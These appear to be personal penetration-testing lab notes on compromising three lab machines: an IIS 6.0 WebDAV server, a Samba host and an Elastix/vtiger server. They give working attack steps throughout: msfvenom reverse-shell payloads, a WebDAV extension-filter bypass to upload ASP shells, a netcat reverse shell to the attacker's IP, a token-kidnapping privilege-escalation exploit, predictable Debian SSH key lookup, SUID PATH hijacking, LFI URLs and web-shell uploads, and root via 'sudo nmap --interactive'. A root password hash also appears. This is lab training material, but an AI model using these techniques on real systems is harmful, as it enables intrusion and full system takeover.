Microsoft IIS httpd 6.0

## Page 396

hMailServer pop3d
get a list of the email address to try

Microsoft Windows RPC
Microsoft Windows netbios-ssn
hMailServer imapd



it is vulner to web dev


msfvenom -p java/jsp_shell_reverse_tcp LHOST=10.11.0.72 LPORT=4445 -f raw
> shell.jsp


you can use davtest to upload things and only html and text is allowed .




vti_encoding:SR|utf8-nl
RealmName:ralph
PasswordDir:c:\\inetpub\\wwwroot\\_vti_pvt
InheritPermissions:false




access.cnf
botinfs.cnf
service.cnf
service.pwd
writeto.cnf


http://10.11.1.229/_vti_pvt/service.cnf

http://10.11.1.229/_vti_pvt/access.cnf

## Page 397

vti_encoding:SR|utf8-nl
RealmName:ralph
PasswordDir:c:\\inetpub\\wwwroot\\_vti_pvt -- > against this folder
InheritPermissions:false


Use

To see what kind of web server the target has use " whatweb <ip>

davtest -url http://10.11.1.229/test1 -uploadfile /root/Documents/229/hi.html
-uploadloc hi.html

We looked at vti_ exploit and there was nothing
Look at for iis 6.0 exploit




 Server: Microsoft-IIS/6.0
+ Retrieved x-powered-by header: ASP.NET
+ The anti-clickjacking X-Frame-Options header is not present.
+ The X-XSS-Protection header is not defined. This header can hint to the user
agent to protect against some forms of XSS
+ The X-Content-Type-Options header is not set. This could allow the user
agent to render the content of the site in a different fashion to the MIME type
+ Retrieved x-aspnet-version header: 1.1.4322
+ No CGI Directories found (use '-C all' to force check all possible dirs)
+ OSVDB-397: HTTP method 'PUT' allows clients to save files on the web
server.
+ Retrieved dasl header: <DAV:sql>
+ Retrieved dav header: 1, 2
+ Retrieved ms-author-via header: DAV
+ Uncommon header 'ms-author-via' found, with contents: DAV
+ Allowed HTTP Methods: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST,
COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH

## Page 398

+ OSVDB-5646: HTTP method ('Allow' Header): 'DELETE' may allow clients to
remove files on the web server.
+ OSVDB-397: HTTP method ('Allow' Header): 'PUT' method could allow clients
to save files on the web server.
+ OSVDB-5647: HTTP method ('Allow' Header): 'MOVE' may allow clients to
change file locations on the web server.
+ Public HTTP Methods: OPTIONS, TRACE, GET, HEAD, DELETE, PUT, POST,
COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK, UNLOCK, SEARCH
+ OSVDB-5646: HTTP method ('Public' Header): 'DELETE' may allow clients to
remove files on the web server.
+ OSVDB-397: HTTP method ('Public' Header): 'PUT' method could allow clients
to save files on the web server.
+ OSVDB-5647: HTTP method ('Public' Header): 'MOVE' may allow clients to
change file locations on the web server.
+ WebDAV enabled (LOCK SEARCH PROPFIND PROPPATCH MKCOL UNLOCK
COPY listed as allowed)
+ OSVDB-13431: PROPFIND HTTP verb may show the server's internal IP
address: http://10.11.1.229/_vti_txt/
+ OSVDB-473: /_vti_pvt/access.cnf: Contains HTTP server-specific access
control information. Remove or ACL if FrontPage is not being used.
+ OSVDB-473: /_vti_pvt/botinfs.cnf: FrontPage file found. This may contain
useful information.
+ OSVDB-473: /_vti_pvt/bots.cnf: FrontPage file found. This may contain useful
information.
+ OSVDB-473: /_vti_pvt/service.cnf: Contains meta-information about the web
server Remove or ACL if FrontPage is not being used.
+ OSVDB-473: /_vti_pvt/services.cnf: Contains the list of subwebs. Remove or
ACL if FrontPage is not being used. May reveal server version if Admin has
changed it.
+ OSVDB-473: /_vti_pvt/writeto.cnf: Contains information about form handler
result files. Remove or ACL if FrontPage is not being used.
+ OSVDB-3233: /_private/: FrontPage directory found.
+ /_vti_pvt/uniqperm.cnf: FrontPage/Sharepointfile available.
+ 7688 requests: 0 error(s) and 28 item(s) reported on remote host
+ End Time:             2018-05-07 17:01:30 (GMT-4) (907 seconds)
----------------------------------------------------------------------

The above nikto messages show that we can do OPTIONS, TRACE, GET, HEAD,
DELETE, PUT, POST, COPY, MOVE, MKCOL, PROPFIND, PROPPATCH, LOCK,

## Page 399

So after googling I saw the Davtest to upload files and then see

//read what dav test does!! You can move put text files into executables

Upload succeeded: http://10.11.1.229/test1/hi.html
root@kali:~/Desktop/lab-connection (1)# davtest

ERROR: Missing -url

/usr/bin/davtest -url <url> [options]

 -auth+      Authorization (user:password)
 -cleanup     delete everything uploaded when done
 -directory+     postfix portion of directory to create
 -debug+      DAV debug level 1-3 (2 & 3 log req/resp to
/tmp/perldav_debug.txt)
 -move          PUT text files then MOVE to executable
 -nocreate      don't create a directory
 -quiet          only print out summary
 -rand+      use this instead of a random string for filenames
 -sendbd+      send backdoors:
               auto - for any succeeded test
               ext - extension matching file name(s) in backdoors/ dir
 -uploadfile+     upload this file (requires -uploadloc)
 -uploadloc+      upload file to this location/name (requires -uploadfile)
 -url+         url of DAV location

Example: /usr/bin/davtest -url http://localhost/davdir

root@kali:~/Desktop/lab-connection (1)# davtest

The use of caddaver is used to bypass IIS filtering

//create the asp
msfvenom -p windows/meterpreter/reverse_tcp LHOST=10.11.0.72
LPORT=4445 -f asp > shell.asp



dav:/test/> put shell.asp shell.txt
Uploading shell.asp to `/test/shell.txt':

## Page 400

Progress: [=============================>] 100.0% of 38302 bytes
succeeded.
dav:/test/> copy shell.txt shell.txt.asp;.txt
Copying `/test/shell.txt' to `/test/shell.txt.asp%3b.txt': succeeded.
dav:/test/> exit
Connection to `10.11.1.229' closed.


//run the shell --> browse to it

The main take from this is to see how you can bypass the
filtering by first running davtest and will tell you what is
allowed, then you can change shell.asp.txt -->> shell.asp;.txt


So the above would work but better methods was used ,

The use of aspcmd.asp and pouya.asp backdoor was used to
upload nc.exe.

Running :

copy \\10.11.0.72\ROPNOP\nc.exe c:\tmp
nc.exe -nv 10.11.0.72 4446 -e cmd.exe

And also the use of the weget.vbs


http://blog.atucom.net/2015/07/one-line-asp-shell.html


//enumeration of the machine



Host Name:              MAIL
OS Name:                Microsoft(R) Windows(R) Server 2003, Standard Edition

## Page 401

OS Version:            5.2.3790 Service Pack 1 Build 3790
OS Manufacturer:           Microsoft Corporation
OS Configuration:         Standalone Server
OS Build Type:           Uniprocessor Free
Registered Owner:           Offsec
Registered Organization:
Product ID:            69712-640-1982305-45237
Original Install Date: 2/17/2008, 7:42:18 PM
System Up Time:            319 Days, 3 Hours, 33 Minutes, 14 Seconds
System Manufacturer:          VMware, Inc.
System Model:             VMware Virtual Platform
System Type:             X86-based PC
Processor(s):          1 Processor(s) Installed.
                 [01]: x86 Family 6 Model 63 Stepping 2 GenuineIntel ~2597 Mhz
BIOS Version:           INTEL - 6040000
Windows Directory:          C:\WINDOWS
System Directory:         C:\WINDOWS\system32
Boot Device:            \Device\HarddiskVolume1
System Locale:           en-us;English (United States)
Input Locale:          en-us;English (United States)
Time Zone:             (GMT-06:00) Central Time (US & Canada)
Total Physical Memory: 511 MB
Available Physical Memory: 315 MB
Page File: Max Size:       678 MB
Page File: Available: 506 MB
Page File: In Use:       172 MB
Page File Location(s): C:\pagefile.sys
Domain:               WORKGROUP
Logon Server:           N/A
Hotfix(s):          1 Hotfix(s) Installed.
                 [01]: Q147222
Network Card(s):          N/A



copy \\10.11.0.162\ROPNOP\accesschk-oldxp.exe c:\tmp\access.exe

access.exe /accepteula -uwdqs "Authenticated Users" c:\

ssh-ra

## Page 402

ssh-rsa
AAAAB3NzaC1yc2EAAAABIwAAAQEAzx6C2kxbb2qPx9eRyW072CYpMhpa2zAlz
gdBcElRS49cvTJlDcjqvC8DlpZL9FplzcfpCmD2xisb0VdHUtG2iteYQG5WaxUEeHd
4t9XRqA9zCU3QjKq4jIDoT1A54HYLoEBk/jTxjUbaczfoFSgcZEOivBIZEM6usJW4g
Dgbpok1UoxHfmn7rRs43rgBKxKMpFZyp0+MsDlvKMZUie6F0mY60E2YSlwoyLAJ
Ki0q1/oWB5Kmd3YtP20LIsVqvmbX7zcMXwXgztff0Wxj1dps0x6i1StYx1l14sU84c
omlceyZjzeYpqMoL+4OtWt4goqTqpiQasnXfv2vhNvCQXQaQ== root@explorer


//services that are ran with high priviledge can be used to run other scripts :)


so with priviledge eslcation you can look for a folder location that has admini
rights and we can upload a shell in and once it execute we get a shell back with
higher privledges




So then after looking at the kernel OS, there was a exploit for server 2003 sp1
called " Token Kidnapping local"
This uses the ISS 6.0 along with the SQL being installed, MS09-012. Googled for
the MS number through the favorite github

https://github.com/SecWiki/windows-kernel-exploits/blob/master/MS09-
012/MS09-012KB952004-CVE-2009-0079-
%E7%83%A4%E8%82%89Churrasco.rar

Then found the exploit and ran the "pr.exe" after reading the exploit you need
to pass it a command

Pr.exe "net user hacker hacker /add"

Added a user hacker
But I was more creative and used the nc.exe in the tmp folder to create
outbound connection to my self again :

It worked and manage to get the proof.txt

## Page 403

accesschk-oldxp.exe

Run some sort of privielsdge checker
//good referennce :


https://simonuvarov.com/privilege-escalation-via-token-kidnapping/




https://github.com/pentestmonkey/windows-privesc-check

## Page 404

\\10.11.0.162\ROPNOP\windows-privesc-check-master c:\tmp\


https://github.com/AlessandroZ/BeRoot --too big

https://www.exploit-db.com/exploits/29374/


we can also use net view

http://carnal0wnage.attackresearch.com/2010/05/more-with-metasploit-and-
webdav.html



http://skidspot.blogspot.co.uk/2010/05/hacking-iis-via-webdav.html



Sufferance – K.I.I.S method
09 May 2018
22:37


ot OS info for 10.11.1.136 from smbclient:
[+] Got OS info for 10.11.1.136 from srvinfo:
     SUFFERANCE Wk Sv PrQ Unx NT SNT sufferance debian server
     platform_id :       500
     os version :       4.9
     server type :       0x809a03



So look for the version of samba and the exploit maybe that put one

NT_STATUS_ACCESS_DENIED

From <https://forums.offensive-security.com/showthread.php?14639-what-to-look-for&highlight=pain>


https://www.exploit-db.com/exploits/37834/
https://www.exploit-db.com/exploits/9950/

## Page 405

https://www.exploit-db.com/exploits/10095/
https://www.samba.org/samba/security/CVE-2009-1886.html

Samba 3.0.24)




ompleted SYN Stealth Scan at 16:25, 3504.56s elapsed (65535 total ports)
Initiating Service scan at 16:25
Scanning 4 services on 10.11.1.136
Completed Service scan at 16:25, 11.49s elapsed (4 services on 1 host)
Initiating OS detection (try #1) against 10.11.1.136
adjust_timeouts2: packet supposedly had rtt of -127102 microseconds.
Ignoring time.
adjust_timeouts2: packet supposedly had rtt of -127102 microseconds.
Ignoring time.
Retrying OS detection (try #2) against 10.11.1.136
adjust_timeouts2: packet supposedly had rtt of -76629 microseconds. Ignoring
time.
adjust_timeouts2: packet supposedly had rtt of -76629 microseconds. Ignoring
time.
Retrying OS detection (try #3) against 10.11.1.136
Retrying OS detection (try #4) against 10.11.1.136
Retrying OS detection (try #5) against 10.11.1.136
NSE: Script scanning 10.11.1.136.
Initiating NSE at 16:26
Completed NSE at 16:26, 4.37s elapsed
Initiating NSE at 16:26
Completed NSE at 16:26, 0.01s elapsed
Nmap scan report for 10.11.1.136
Host is up, received arp-response (0.15s latency).
Not shown: 65531 closed ports
Reason: 65531 resets
PORT STATE SERVICE REASON                VERSION
22/tcp open ssh         syn-ack ttl 64 OpenSSH 4.3p2 Debian 9 (protocol 2.0)
|_auth-owners: root
| ssh-hostkey:
| 1024 88:23:98:0d:9d:8a:20:59:35:b8:14:12:14:d5:d0:44 (DSA)

## Page 406

|_ 2048 6b:5d:04:71:76:78:56:96:56:92:a8:02:30:73:ee:fa (RSA)
113/tcp open ident    syn-ack ttl 64
|_auth-owners: identd
139/tcp open netbios-ssn syn-ack ttl 64 Samba smbd 3.X - 4.X (workgroup:
LOCAL)
|_auth-owners: root
445/tcp open netbios-ssn syn-ack ttl 64 Samba smbd 3.0.24 (workgroup:
LOCAL)
|_auth-owners: root
MAC Address: 00:50:56:89:70:64 (VMware)
No exact OS matches for host (If you know what OS is running on it, see
https://nmap.org/submit/ ).
TCP/IP fingerprint:
OS:SCAN(V=7.50%E=4%D=5/9%OT=22%CT=1%CU=36448%PV=Y%DS=1%DC=D
%G=Y%M=005056%TM
OS:=5AF3595D%P=i686-pc-linux-
gnu)SEQ(SP=CB%GCD=1%ISR=CF%TI=Z%TS=8)OPS(O1=M5
OS:29ST11NW6%O2=M529ST11NW6%O3=M529NNT11NW6%O4=M529ST11N
W6%O5=M529ST11NW6%O
OS:6=M529ST11)WIN(W1=16A0%W2=16A0%W3=16A0%W4=16A0%W5=16A0
%W6=16A0)ECN(R=Y%D
OS:F=Y%T=40%W=16D0%O=M529NNSNW6%CC=N%Q=)T1(R=Y%DF=Y%T=40%
S=O%A=S+%F=AS%RD=0
OS:%Q=)T2(R=N)T3(R=N)T4(R=N)T5(R=Y%DF=Y%T=40%W=0%S=Z%A=S+%F=AR
%O=%RD=0%Q=)T
OS:6(R=N)T7(R=N)U1(R=Y%DF=N%T=40%IPL=164%UN=0%RIPL=G%RID=G%RIP
CK=G%RUCK=G%R
OS:UD=G)IE(R=Y%DFI=N%T=40%CD=S)

Uptime guess: 1.997 days (since Mon May 7 16:30:13 2018)
Network Distance: 1 hop
TCP Sequence Prediction: Difficulty=194 (Good luck!)
IP ID Sequence Generation: All zeros
Service Info: OS: Linux; CPE: cpe:/o:linux:linux_kernel

Host script results:
|_clock-skew: mean: -10s, deviation: 0s, median: -10s
| nbstat: NetBIOS name: SUFFERANCE, NetBIOS user: <unknown>, NetBIOS
MAC: <unknown> (unknown)
| Names:

## Page 407

| SUFFERANCE<00>        Flags: <unique><active>
| SUFFERANCE<03>        Flags: <unique><active>
| SUFFERANCE<20>        Flags: <unique><active>
| \x01\x02__MSBROWSE__\x02<01> Flags: <group><active>
| THINC.LOCAL<1d> Flags: <unique><active>
| THINC.LOCAL<1e> Flags: <group><active>
|_ THINC.LOCAL<00> Flags: <group><active>
| smb-os-discovery:
| OS: Unix (Samba 3.0.24)
| NetBIOS computer name:
| Workgroup: THINC.LOCAL\x00
|_ System time: 2018-05-09T16:25:52-04:00
| smb-security-mode:
| account_used: guest
| authentication_level: share (dangerous)
| challenge_response: supported
|_ message_signing: disabled (dangerous, but default)
|_smbv2-enabled: Server doesn't support SMBv2 protocol

TRACEROUTE
HOP RTT   ADDRESS
1 151.70 ms 10.11.1.136

]



//SMB user enumeration




10.11.1.136:139          - SUFFERANCE
[ games, nobody, proxy, www-data, root, news, bin, mail, daemon, sshd,
man, lp, Debian-exim, gnats, backup, sys, bob, identd, list, irc, statd, sync,
uucp ] ( LockoutTries=0 PasswordMin=5 )


Maybe brute force ?

## Page 408

The shares avaible



  print$         Disk     Printer Drivers
  Bob Share        Disk      Bob Docs
  IPC$        IPC         IPC Service (sufferance debian server)


//So I mounted the directory even though I could not login but Read only
mount works .. strange anyway


After mounting I found 4 files which I am analysing now via the Smba
symlink directory traversal.


So I am trying to view files that can be useful to me.


    SSH key – only the config files not the keys
    Etc/passwd - yes
    Etc/shadow - no



     So we cannot accces the keys .. enumearte more and more


     So in the bob folder there is nothing can be useful and I can read it .


     total 40K
     drwx------ 1 root root 0 May 10 02:34 .
     drwx------ 1 root root 0 Oct 6 2008 ..
     -rwx------ 1 root root 3.6K May 10 05:30 .bash_history
     drwx------ 1 root root 0 May 10 12:38 files
     drwx------ 1 root root 0 Jan 29 2011 .ssh

## Page 409

-rwx------ 1 root root 36K Mar 28 00:35 unix-privesc-check



Best thing is to look at your diretories and see what you want to see
on the victims.. Then you can use that as starting point . For example
/bin/netcat would it work ?


So other similar files like /var/logs
Cdrom ?


Nothng there


We can access root but cannot do much with it . There is the proof
but canot access


We found this

PSYWtty1 also there this exploit aptitude file

]look at the var/ cache



Ssh cache


Auth keeys

ssh-dss
AAAAB3NzaC1kc3MAAACBAOgzzMCD3Im5bRnAVdV3yLwTsyNAi3IiFShIfx9bUcUNmyFDM7SaFr
VBuuIW+2qnDF7vybPiMNI9/dQ7ck2gLUqPu2F4gfXml8W9RKcqTOVksRmQ5s0O4c88mCqV3F1
nzKKMSZbK9yYWbafabX91f2SinBQZbfMGv8+R2TyE78LjAAAAFQDXtJ7Pca0RkEBFcBLfPzmCUBp
SeQAAAIEAlK4NYlfGt3uInBaKG0kK/N0nZwX7ji++5xSiLLjI/0M9xacdWaZcPBZ4GretGGIhnYEPlBo
te8GlG1Ap7li39ATazIXJQguG+Mgun3de73RugX/oGsUt5oatCS2Lo9mfRBijlVYChLyQbgkZMwKzi
wR1BHUWE/jkCKT7bPEJvw8AAACBAJZHIWHJybvrIcs9oB5hTL/8r+C9gDx+R3vcEFQq58D/UDi5F
WzA71IZfcOt2+EPabP77gB6Ad/nNy3BrqmkocwLX+Of1uwMhgD63UeE5fUOuIbW+z4OF1M9tuz
FAGALDMHJSx8U8Z11lsiuO4Owx11pAo8Ebq0sKNDd0GzvVQxE root@debian40server

## Page 410

Known hosts
|1|g1XYsw4t6FzrZtpCBs3vRTksvqA=|2cnMAus+FLyAnLYb3GHn8tT4Nag= ssh-rsa
AAAAB3NzaC1yc2EAAAABIwAAAQEAyjxjmvZVP9H18SAGDc/hMku0RzVqt6AQsTHjgxIm3EJosBz
PPUK0jIdBKaT7wGy6FA+8ZJTGsHiu/+fZ2h02V6YMw3wxHH3FR9ZDwL0carHKovHLLg/4xbx/IF4
ML6Wcyx5/oAqhk6BjV8CAmA+qItqcljM0m092GaZLSMz3CifBLHwNzRerfm9UJeK8QOviIu0n3N
OmRb0Hdfy7BelJzfeIMlCTFXuQDdJ6vqJOJhxhlrQddu6+bMpFka1wN6Gd6/fI/5IxLX4FyIsr007NYI
4jgbiY7uGCiQxv8FFGR1FcLBJEsFwtdf2grmx4XjpKsdoi00R2wAmMnuu6UPDPBQ==




So it looks to be that the keys used on the machine the public keys are vulnerable to be brute
force with the private keys, so having a look online for authorized leys we found brute forcing
it using the private keys, to discover what kind of keys we need we do the following command
:


ssh-keygen -l -f targetkey.pub


1024 SHA256:pazdjoHxCGr2tjH16FVEvuwUTtHte8xK1EJ2nmWSHx4
root@debian40server (DSA)


From <https://github.com/g0tmi1k/debian-ssh>



It will tell you what kind of keys RSA or DSA, so we needs DSA
We start to brute force the keys but there is a easier way you can grep
through the private keys based on the content of the public keys we have.
We need to download the DSA keys from the github (
https://github.com/g0tmi1k/debian-ssh> ) The idea is that the DSA folder would contain
public keys and private key


//the use of grep -lr allows you to grep through the content of the public
key and then you can select the private key with it and use it,
We are searching through the public keys for sufferance's public key.
Then we will use the private of it and boom we are in!



The DSA 1024 folder contains both private and public key.


root@kali:~/Downloads/dsa/1024# ls -lah | grep
f1fb2162a02f0f7c40c210e6167f05ca-16858

## Page 411

-rw------- 1 root root 672 May 14 2008
f1fb2162a02f0f7c40c210e6167f05ca-16858
-rw-r--r-- 1 root root 608 May 14 2008
f1fb2162a02f0f7c40c210e6167f05ca-16858.pub
root@kali:~/Downloads/dsa/1024#



root@kali:~/Downloads/dsa/1024# grep -lr
AAAAB3NzaC1kc3MAAACBAOgzzMCD3Im5bRnAVdV3yLwTsyNAi3IiFShIfx9
bUcUNmyFDM7SaFrVBuuIW+2qnDF7vybPiMNI9/dQ7ck2gLUqPu2F4gfXml
8W9RKcqTOVksRmQ5s0O4c88mCqV3F1nzKKMSZbK9yYWbafabX91f2SinB
QZbfMGv8+R2TyE78LjAAAAFQDXtJ7Pca0RkEBFcBLfPzmCUBpSeQAAAIEAlK
4NYlfGt3uInBaKG0kK/N0nZwX7ji++5xSiLLjI/0M9xacdWaZcPBZ4GretGGIhn
YEPlBote8GlG1Ap7li39ATazIXJQguG+Mgun3de73RugX/oGsUt5oatCS2Lo9
mfRBijlVYChLyQbgkZMwKziwR1BHUWE/jkCKT7bPEJvw8AAACBAJZHIWHJy
bvrIcs9oB5hTL/8r+C9gDx+R3vcEFQq58D/UDi5FWzA71IZfcOt2+EPabP77gB
6Ad/nNy3BrqmkocwLX+Of1uwMhgD63UeE5fUOuIbW+z4OF1M9tuzFAGA
LDMHJSx8U8Z11lsiuO4Owx11pAo8Ebq0sKNDd0GzvVQxE ./*.pub
./f1fb2162a02f0f7c40c210e6167f05ca-16858.pub

//Once you found the key try to login with it.

ssh -i f1fb2162a02f0f7c40c210e6167f05ca-16858 bob@10.11.1.136 -v

While looking through the enumeration we noticed that the file SUID was different and off .. It
had a random file in it.


find / -perm -u=s -type f 2>/dev/null

## Page 412

//Explanation of SETUID




-rwsr-xr-x 1 root root 6923 2008-10-07 19:38
/usr/local/bin/uploadtosecure



     so the rws part dentoes that ,setuid permission for the
     uploadtosecure is setup so it makes it will run/execute the file with
     privielges and permission of its owner

     so the setuid is used so so that when an executable is launched, it
     does not run with the privileges of the user who launched it, but with
     that of the file owner instead.
     So, for example, if an executable has the setuid bit set on it, and it's
     owned by root, when launched by a normal user, it will run with root
     privileges. It should be clear why this represents a potential security
     risk, if not used correctly.
     so we need to look for suids that have ROOT permissions and we can
     modify it and run whatever we want.

## Page 413

Check uploadtosecure file using strings to see what it does


bob@sufferance:/tmp$ strings uploadtosecure
/lib/ld-linux.so.2
__gmon_start__
libc.so.6
_IO_stdin_used
puts
system
__libc_start_main
GLIBC_2.0
PTRh0
[^_]
Archiving files to secure server...
scp -r file/tobesecured/* 10.10.11.100:/var/www/html/files/
bob@sufferance:/tmp$



so we know that the script run scp and copies files
we need to replace SCP with something else so when the uploadtosecure
is ran it will run our version of SCP


//testing --- it works but it fails to get me Shell as ROOT
export PATH=.:$PATH ( this will set the path to be home dir first )

echo "/bin/bash" > /home/bob/files/scp

chmod 777 scp

and it works we get it to run scp

bob@sufferance:~/files$ ls -lah
total 20K
drwxrwxrwt 3 root root 4.0K 2018-05-13 13:10 .
drwxr-xr-x 4 bob     1000 4.0K 2018-05-13 11:51 ..
-rwxr--r-- 1 nobody nogroup 0 2008-10-09 18:55 Contract Mr. Suzuki.txt

## Page 414

-rwxr--r-- 1 nobody nogroup 28 2016-01-07 21:02 Draft Contract Mr.
Yamamoto.txt
lrwxrwxrwx 1 nobody nogroup 30 2018-05-12 09:42 rootfs ->
../../../../../../../../../../
-rwxrwxrwx 1 bob bob           10 2018-05-13 13:10 scp
drwx------ 2 root root 4.0K 2008-10-07 19:39 tobesecured
bob@sufferance:~/files$ /usr/local/bin/uploadtosecure
Archiving files to secure server...
bash-3.1$ i
bash: i: command not found
bash-3.1$ id
uid=1001(bob) gid=1001(bob) groups=1001(bob)
bash-3.1$ whoami
bob


//attempt 2
//tried didnt work as source .c to compile it my self but nah !!
#include <stdio.h>
#include <stdlib.h>
#include <sys/types.h>
#include <unistd.h>
int main()
{
 setuid(0);
 system( "/bin/sh -i" );
}

//finally

so after trying using the /bin/bash to work and it kept failing i used a
"scp.elf" msfvenom handler .. obv elf being linux it would work.
I moved it across to /home/bob as it was set in my PATH (echo $PATH)


start the listener then we are in!!

msfvenom -p linux/x86/meterpreter/reverse_tcp LHOST=10.11.0.162
LPORT=4445 -f elf > scp.elf

## Page 415

217
Monday, May 14, 2018
12:29 AM




https://10.11.1.217/mail/program/


Default details

## Page 416

Admin admin

https://www.exploit-db.com/exploits/39245/

//Enumeration of the machine

Not shown: 65520 closed ports
PORT    STATE SERVICE VERSION
22/tcp open ssh        OpenSSH 4.3 (protocol 2.0)
| ssh-hostkey:
| 1024 1a:f6:e5:4c:f5:65:5c:a3:79:ce:e1:30:f9:5a:9c:af (DSA)
|_ 2048 b1:9e:c8:ea:eb:4c:fc:55:cb:1e:4d:4c:40:6e:80:f2 (RSA)
25/tcp open smtp?
|_smtp-commands: hotline.localdomain, PIPELINING, SIZE 10240000, VRFY,
ETRN, ENHANCEDSTATUSCODES, 8BITMIME, DSN,
80/tcp open http        Apache httpd 2.2.3
|_http-server-header: Apache/2.2.3 (CentOS)
|_http-title: Did not follow redirect to https://10.11.1.217/
110/tcp open pop3?
111/tcp open rpcbind 2 (RPC #100000)
| rpcinfo:
| program version port/proto service
| 100000 2          111/tcp rpcbind
| 100000 2          111/udp rpcbind
| 100024 1          884/udp status
|_ 100024 1          887/tcp status
143/tcp open imap?
443/tcp open ssl/http Apache httpd 2.2.3 ((CentOS))
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Apache/2.2.3 (CentOS)
|_http-title: Elastix - Login page

## Page 417

| ssl-cert: Subject:
commonName=localhost.localdomain/organizationName=SomeOrganization/s
tateOrProvinceName=SomeState/countryName=--
| Not valid before: 2012-03-23T19:29:13
|_Not valid after: 2013-03-23T19:29:13
|_ssl-date: 2018-05-14T09:37:35+00:00; -48s from scanner time.
887/tcp open status             1 (RPC #100024)
993/tcp open imaps?
995/tcp open pop3s?
3306/tcp open mysql?
|_mysql-info: ERROR: Script execution failed (use -d to debug)
4190/tcp open sieve?
4445/tcp open upnotifyp?
4559/tcp open hylafax?
5038/tcp open asterisk Asterisk Call Manager 1.1
MAC Address: 00:50:56:89:23:F0 (VMware)
Aggressive OS guesses: Linux 2.6.18


//Manual finger printing
We know FREE PBX is not installed
RoundCubeMail          0.3.1
Elastix
 elastix     2.2.0     14
openfire elastix exploit
  openfire     3.5.1        2
asterisk call manager 1.1




https://10.11.1.217/vtigercrm/graph.php?current_language=../../../../../../../../
/etc/amportal.conf%00&module=var/www/cgi-bin

Read the text on the screen google it

## Page 418

//discovery of first LFI


The use of this :
https://10.11.1.217/vtigercrm/modules/com_vtiger_workflow/sortfieldsjson.p
hp?module_name=../../../../../../../../etc/passwd%00
https://10.11.1.217/vtigercrm/modules/com_vtiger_workflow/sortfieldsjson.php?module_name=../
../../../../../../../etc/passwd%00


We used lfi for the logo to be uploaded with CRM5
Settings -> settings company details.


WE upload logo as "c99.php;.jpg" then use burp suite to intercept it and
change the file extension to c99.php
The use of b374k is always very helpful better than c99.php


https://10.11.1.217/vtigercrm/test/

This is the LFI way :

https://10.11.1.217/vtigercrm/test/logo/c99.php
For some reason it didn’t work again so I used b374k.php shell which is amazing
https://webshell.co/

Linux enumeration :
//shadow file was attempted to be cracked but no results

root:$1$uF5XC.Im$8k0Gkw4wYaZkNzuOuySIx/:16902:0:99999:7:::

## Page 419

The machine is running :

CentOS release 5.6 (Final)
/tmp>uname -mrs
Linux 2.6.18-238.12.1.el5 i686
/tmp>


//An email for the user asterisk which we were logged in as but nothing
really about it l


Thu, 21 Apr 2016 00:37:01 -0400 - No event handler for event 'fullybooted'

From asterisk@hotline.localdomain Tue May 15 08:40:14 2018
Return-Path: <asterisk@hotline.localdomain>
X-Original-To: asterisk
Delivered-To: asterisk@hotline.localdomain
Received: by hotline.localdomain (Postfix, from userid 100)
     id A8215D2BDF; Tue, 15 May 2018 08:40:14 -0400 (EDT)
From: root@hotline.localdomain (Cron Daemon)
To: asterisk@hotline.localdomain
Subject: Cron <asterisk@hotline> /var/lib/asterisk/bin/freepbx-cron-
scheduler.php
Content-Type: text/plain; charset=UTF-8

## Page 420

Auto-Submitted: auto-generated
X-Cron-Env: <SHELL=/bin/sh>
X-Cron-Env: <HOME=/var/lib/asterisk>
X-Cron-Env: <PATH=/usr/bin:/bin>
X-Cron-Env: <LOGNAME=asterisk>
X-Cron-Env: <USER=asterisk>
Message-Id: <20180515124014.A8215D2BDF@hotline.localdomain>
Date: Tue, 15 May 2018 08:37:01 -0400 (EDT)

Tue, 15 May 2018 08:37:01 -0400 - Got event.. fullybooted
Tue, 15 May 2018 08:37:01 -0400 - No event handler for event 'fullybooted'




After looking around I noticed the "sudo -l" command shows a lot of
commands are available as sudo to the asterisk user

## Page 421

Then after having a look I noticed NMAP is there meaning I can run NMAP as
sudo!

//NMAP EXPLOIT
So make sure you are running NMAP as "sudo"
"sudo nmap --interactive"
!sh
Id

## Page 422

Not shown: 65520 closed ports
PORT    STATE SERVICE VERSION
| 1024 1a:f6:e5:4c:f5:65:5c:a3:79:ce:e1:30:f9:5a:9c:af (DSA)
|_ 2048 b1:9e:c8:ea:eb:4c:fc:55:cb:1e:4d:4c:40:6e:80:f2 (RSA)
|_http-server-header: Apache/2.2.3 (CentOS)
|_http-title: Did not follow redirect to https://10.11.1.217/

## Page 423

| program version port/proto service
| http-robots.txt: 1 disallowed entry
|_/
|_http-server-header: Apache/2.2.3 (CentOS)
| Not valid before: 2012-03-23T19:29:13
|_Not valid after: 2013-03-23T19:29:13
MAC Address: 00:50:56:89:23:F0 (VMware)
Aggressive OS guesses: Linux 2.6.18
We know FREE PBX is not installed




root:x:0:0:root:/root:/bin/bash
bin:x:1:1:bin:/bin:/sbin/nologin
daemon:x:2:2:daemon:/sbin:/sbin/nologin
adm:x:3:4:adm:/var/adm:/sbin/nologin
lp:x:4:7:lp:/var/spool/lpd:/sbin/nologin
sync:x:5:0:sync:/sbin:/bin/sync
shutdown:x:6:0:shutdown:/sbin:/sbin/shutdown
halt:x:7:0:halt:/sbin:/sbin/halt
mail:x:8:12:mail:/var/spool/mail:/sbin/nologin
news:x:9:13:news:/etc/news:
uucp:x:10:14:uucp:/var/spool/uucp:/sbin/nologin
operator:x:11:0:operator:/root:/sbin/nologin
games:x:12:100:games:/usr/games:/sbin/nologin
gopher:x:13:30:gopher:/var/gopher:/sbin/nologin
ftp:x:14:50:FTP User:/var/ftp:/sbin/nologin
nobody:x:99:99:Nobody:/:/sbin/nologin
mysql:x:27:27:MySQL Server:/var/lib/mysql:/bin/bash
distcache:x:94:94:Distcache:/:/sbin/nologin
vcsa:x:69:69:virtual console memory owner:/dev:/sbin/nologin
pcap:x:77:77::/var/arpwatch:/sbin/nologin
ntp:x:38:38::/etc/ntp:/sbin/nologin
cyrus:x:76:12:Cyrus IMAP Server:/var/lib/imap:/bin/bash
dbus:x:81:81:System message bus:/:/sbin/nologin
apache:x:48:48:Apache:/var/www:/sbin/nologin
mailman:x:41:41:GNU Mailing List Manager:/usr/lib/mailman:/sbin/nologin

## Page 424

rpc:x:32:32:Portmapper RPC user:/:/sbin/nologin
postfix:x:89:89::/var/spool/postfix:/sbin/nologin
asterisk:x:100:101:Asterisk VoIP PBX:/var/lib/asterisk:/bin/bash
rpcuser:x:29:29:RPC Service User:/var/lib/nfs:/sbin/nologin
